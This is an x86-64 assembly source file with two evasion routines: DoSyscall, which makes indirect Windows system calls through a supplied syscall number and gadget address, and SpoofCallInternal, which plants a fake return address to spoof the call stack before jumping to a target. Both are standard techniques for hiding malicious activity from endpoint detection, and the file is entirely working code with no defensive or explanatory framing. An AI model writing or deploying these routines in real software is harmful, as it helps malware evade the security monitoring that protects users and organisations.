.intel_syntax noprefix
.global DoSyscall

.text

// extern "C" fn DoSyscall(ssn: u16, gadget: usize, arg_count: usize, args_ptr: [*]const usize) usize;
// RCX = ssn
// RDX = gadget
// R8  = arg_count
// R9  = args_ptr

DoSyscall:
    push rbp
    mov rbp, rsp
    
    // Save non-volatile registers we will modify
    push rbx
    push rsi
    push rdi
    
    mov eax, ecx      // EAX = ssn
    mov r11, rdx      // R11 = gadget address
    
    mov rbx, r8       // RBX = arg_count
    mov rsi, r9       // RSI = args_ptr
    
    // Calculate space: max(4, arg_count) * 8
    mov rdi, rbx
    cmp rdi, 4
    jge .check_align
    mov rdi, 4
.check_align:
    shl rdi, 3        // rdi = bytes needed
    
    // Maintain 16-byte alignment before the `call r11`
    mov rcx, rsp
    sub rcx, rdi
    and rcx, -16
    mov rsp, rcx
    
    // Copy arguments to stack
    test rbx, rbx
    jz .do_call       // if arg_count == 0
    
    mov rcx, rbx      // loop count = arg_count
    xor rdx, rdx      // offset = 0
.copy_loop:
    mov r10, qword ptr [rsi + rdx*8]
    mov qword ptr [rsp + rdx*8], r10
    inc rdx
    loop .copy_loop
    
.do_call:
    // Load first 4 args into registers
    mov rcx, qword ptr [rsp + 0]
    mov rdx, qword ptr [rsp + 8]
    mov r8,  qword ptr [rsp + 16]
    mov r9,  qword ptr [rsp + 24]
    
    mov r10, rcx
    call r11
    
    // Epilogue: Restore RSP from RBP
    lea rsp, [rbp - 24]
    pop rdi
    pop rsi
    pop rbx
    pop rbp
    ret

.global SpoofCallInternal
SpoofCallInternal:
    // RCX = target
    // RDX = arg1
    // R8  = arg2
    // R9  = arg3
    // [RSP+0x28] = arg4
    // [RSP+0x30] = gadget
    // [RSP+0x38] = cleanup
    
    push rbp
    mov rbp, rsp
    
    // [rbp+0x00] = old rbp
    // [rbp+0x08] = ret addr
    // [rbp+0x30] = 5th arg (arg4)
    // [rbp+0x38] = 6th arg (gadget)
    // [rbp+0x40] = 7th arg (cleanup)

    mov rax, rcx             // rax = target
    mov rcx, rdx             // rcx = arg1
    mov rdx, r8              // rdx = arg2
    mov r8, r9               // r8  = arg3
    mov r9, qword ptr [rbp + 0x30] // r9  = arg4
    
    // Prepare spoofed frame
    lea r10, [rip + 1f]      // real ret
    push r10
    
    mov r11, qword ptr [rbp + 0x40] // cleanup
    sub rsp, r11                   // shadow space
    
    mov r10, qword ptr [rbp + 0x38] // gadget
    push r10                        // fake ret
    
    jmp rax

1:
    mov rsp, rbp
    pop rbp
    ret
